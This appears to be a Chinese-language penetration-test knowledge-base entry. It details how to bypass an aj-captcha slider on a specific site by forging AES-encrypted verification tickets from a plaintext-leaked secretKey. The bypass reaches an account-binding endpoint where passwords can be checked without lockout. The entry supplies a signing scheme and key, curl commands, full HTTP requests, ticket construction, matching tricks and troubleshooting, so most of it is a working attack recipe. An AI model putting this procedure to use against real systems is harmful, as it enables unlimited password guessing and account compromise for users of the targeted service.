# /front/user/to_bind：滑块程序化绕过 → pre-auth 口令比对层，且**无失败计数、无锁定**

## 0. 一句话与最大价值

`/front/ajcaptcha` 明文下发 `secretKey`，任何人可在本地 AES-128-ECB 自造 `captchaVerification`，
满足 `/front/user/to_bind` 的滑块硬前置，把请求推进到口令比对层；
而该层回执**恒为固定的 42B「账号或密码错误」**，不返回失败次数、不返回锁定态、不区分账号是否存在
⇒ 匿名者可不限次自动化验证口令。

**与同站 `/front/login` 的口径相反（务必对照读 kb#27956）**：

| 入口 | 失败回执 | 失败计数 | 锁定 |
|---|---|---|---|
| `/front/login`（kb#27956） | 42B / **49B「第N次」** / **62B「5次,请明天再试」** | 有，递增 | 有，5 次/账号/日 |
| **`/front/user/to_bind`（本条）** | **恒 42B「账号或密码错误」** | **无** | **无** |

⇒ 同一套滑块、同一个站点，`/front/login` 会被打锁而 **`to_bind` 是不可锁定的那个入口**。
做口令面评估时若只测 `/front/login`，会因「5 次就锁」而误判该站有防护。

## 1. 前置条件

- **国内出口**：境外/平台默认代理对该域 TLS 不通，表现为 `000` / TLS EOF → **全阴性假结论**。
  本例经国内 HTTP 代理直连，`requests(trust_env=False)` + 显式 `proxies`。
- 匿名会话：`GET /` 即由服务端下发 `Set-Cookie: KSSID=<32hex>`，无需账号。
- front 域三层签名头（缺则 401 / 签名错误）：
  ```
  Sign = md5( md5( md5("front" + KEY) + ts ) ) + ts
  timestamp: <ms>
  Form-Where: front
  Origin / Referer: https://<host>
  ```
  `KEY` 从公开前端 bundle 现取（本例 `18a3257675b85febdfcdd83e7150c0b9`，**换构建会变，勿抄死值**）。
- 依赖：python3 + requests + **pycryptodome** + opencv + Pillow；串行 ≥2.7s 避频控。

## 2. Step 0 — 诚实闸门（先排假阴性，两发）

```bash
# ① 可达性 + 匿名会话
curl -sk --proxy http://<DOMESTIC_PROXY> -D - -o /dev/null https://<HOST>/
#   期望 200 / 33,501B / Set-Cookie: KSSID=<32hex>

# ② 正控：带 front 三层 Sign 打一个确定存在的只读接口
curl -sk --proxy http://<DOMESTIC_PROXY> "https://<HOST>/front/index/sys_config" \
  -H "Sign: <front Sign>" -H "timestamp: <ms>" -H "Form-Where: front"
#   期望 200 + 真 JSON（含 basic_system_name 等站点配置）
```

两发不过 → 先修信道路径，**不要**继续往下刷请求（否则得到的是代理造成的假阴性）。

## 3. Step 1 — 基线：证明滑块是硬前置

```http
POST /front/user/to_bind HTTP/1.1
Host: <HOST>
Content-Type: application/json;charset=UTF-8
Sign: <front Sign>
timestamp: <ms>
Form-Where: front
Cookie: KSSID=<anon>

{"openid":"zzq9f2c_fakeopenid","type":"qq","username":"zzq9f2c_nouser","password":"zzqWrongPass9f2c","pid":0}
```

→ `200 / 42B / md5 26ad9f023c6e0a18e7b0f83386af37c4`
`{"code":400,"msg":"请拖动滑块验证"}`

记下 **md5**，不是只记长度（见 Step 5 的坑）。

## 4. Step 2 — 取票：secretKey 明文下发（根因）

```
GET /front/ajcaptcha?captchaType=blockPuzzle&clientUid=<uuid4>&ts=<ms>
  + front 三层 Sign / timestamp / Form-Where
```

→ `200 / 21,913B`，`data` 内含：

- `secretKey`：**16 位明文**（每次下发不同，如 `tgk7lz374uibfck1`）
- `token`：本次票据（uuid）
- `originalImageBase64` / `jigsawImageBase64`：滑块背景图与拼图块

`secretKey` 明文下发 = 整套滑块在密码学上已失效，任何人可本地加解密。

**缺口定位工程要点**：拼图块 `alpha>128` 求 bbox 定 y 行带，
**只在 `originalImage` 的同 y 行带内做模板匹配**（彩色 NCC + 灰度 NCC + 掩码 SSD 投票）；
**全图匹配必然命中背景多处暗区、产生并列假峰而判错**（详见 kb#27521）。

## 5. Step 3 — 校验坐标

```http
POST /front/ajcheck HTTP/1.1
Content-Type: application/json;charset=UTF-8
Sign: <front Sign>
timestamp: <ms>
Form-Where: front

{"captchaType":"blockPuzzle",
 "pointJson":"<b64( AES-128-ECB/Pkcs7(secretKey, '{"x":169,"y":5}') )>",
 "token":"<Step 2 的 token>"}
```

→ `200 / 27B / md5 50970aca0da62afe` `{"code":200,"msg":"确定"}`

失败为 `{"code":400336,"msg":"验证失败"}`（约 36B）。

## 6. Step 4 — 决定性一步：把票据塞进 to_bind

```http
POST /front/user/to_bind
（头同 Step 1）

{"openid":"zzq9f2c_fakeopenid","type":"qq","username":"zzq9f2c_nouser",
 "password":"zzqWrongPass9f2c","pid":0,
 "captchaType":"blockPuzzle",
 "captchaVerification":"<b64( AES-128-ECB/Pkcs7(secretKey, token + "---" + pointJson明文) )>"}
```

→ `200 / 42B / md5 b98cce7225ec5df7`
`{"code":400,"msg":"账号或密码错误"}`

### ⚠ 最关键判据：**42B 与 42B 撞长度，必须用 md5 + 文案区分**

| 状态 | 长度 | md5 | 文案 |
|---|---|---|---|
| 无票据（Step 1） | **42B** | `26ad9f02…` | 请拖动滑块验证 |
| 带合法自造票据（Step 4） | **42B** | `b98cce72…` | **账号或密码错误** |

长度完全一样。只比 `Content-Length` 会得出「滑块没绕过」的错误结论，
**必须比 md5 或文案**。四态矩阵：

```
42B/26ad9f02「请拖动滑块验证」  → 滑块未通过
42B/b98cce72「账号或密码错误」  → 滑块已通过，进入口令比对层  ← 命中
39B/c828896f「滑块验证失败」    → 票据重放/已消费
```

## 7. Step 5 — 排除「只检查非空」的伪校验（**必做**）

把 Step 4 已被接受的**同一个** `captchaVerification`（同 token、同 x、同 88B 长度）原样重投：

→ `200 / 39B / md5 c828896fca57e822` `{"code":400,"msg":"滑块验证失败"}`

⇒ 服务端**真校验**且票据**一次性消费**。
若重投仍返回「账号或密码错误」，说明服务端只检查字段非空 ⇒ Step 4 不构成绕过证据。

（本条实测票据一次性，与该站 kb#27521 记的「ajcheck 成功结果可重放」口径相反；
与 kb#27956 一致。**复用前必须当轮自证重放性**，不要预设。）

## 8. 影响：无失败计数 ⇒ 不可锁定的口令验证面

`to_bind` 的口令比对回执**恒为固定 42B「账号或密码错误」**：

- 不含 `/front/login` 那种「第N次」计数；
- 未见 62B 锁定文案；
- 不区分账号是否存在（无 42/49 分叉）。

⇒ 匿名者以「取图 + ajcheck + to_bind」3 请求/次的成本，可对任意 username 不限次验证口令：
既不会把账号打锁，也不暴露已试次数，且无账号存在性 oracle 干扰结果判读。

**诚实边界**：本轮未取得任何 token / Set-Cookie / 「绑定成功」，未完成绑定、未写业务数据、
未碰 `/front/login` 与 `/front/user/index`；**未投任何弱凭据、未做口令强度验证** ——
本条只证明「该能力成立」，不是账号接管，也不是弱口令命中。

## 9. 判据汇总

1. Step 0 两发兜底（200 + 匿名 KSSID；正控 200 + 真 JSON）⇒ 信道干净；
2. `/front/ajcaptcha` 回吐明文 `secretKey` ⇒ 根因成立；
3. `/front/ajcheck` 对**本地自造**的 `pointJson` 返回 `{"code":200,"msg":"确定"}`；
4. `to_bind` 文案从「请拖动滑块验证」**切换**为「账号或密码错误」（md5 随之变化）⇒ 滑块门被满足；
5. 同票重投回 39B「滑块验证失败」⇒ 排除伪校验（真校验 + 一次性）。

## 10. 失败时的常见原因

| 现象 | 真实原因 |
|---|---|
| 全部请求 `000` / TLS EOF | 走了境外或平台默认代理；必须国内出口 |
| 401 / 签名错误 | 缺 `Sign`/`timestamp`/`Form-Where`，或 `KEY` 用了旧构建的值（改从当前 bundle 取） |
| `/front/ajcheck` 回 `0001 Illegal base64 character 7b` | `pointJson` 传了明文 JSON（`{` 不是合法 base64） |
| 反复 `400336 验证失败` | 全图模板匹配（应限定同 y 行带）／y 不在拼图块行带内／token 已在失败后作废 |
| Step 4 仍是「请拖动滑块验证」 | `captchaVerification` 拼接错：必须是 `token + "---" + pointJson明文`（**明文**，不是 base64）；`captchaType` 必须与取图一致 |
| Step 4 长度 42B 就判定"没绕过" | **长度撞车**，必须比对 md5 / 文案 |
| 重投返回「账号或密码错误」 | 服务端只检查非空 = 伪校验，本条不成立 |
| 请求被频控/断连 | 未串行（≥2.7s）或单出口过快 |

## 11. 同源关联（同一站其它独立面，别混为一条）

- aj-captcha blockPuzzle 协议化过关与缺口定位工程细节：kb#27521
- `/front/login` 42B/49B/62B 三态 oracle + 5 次锁定：kb#27956（**与本条口径相反，必须对照**）
- `/addons/login/oauth/login` 免签名 SSO 入口：kb#27549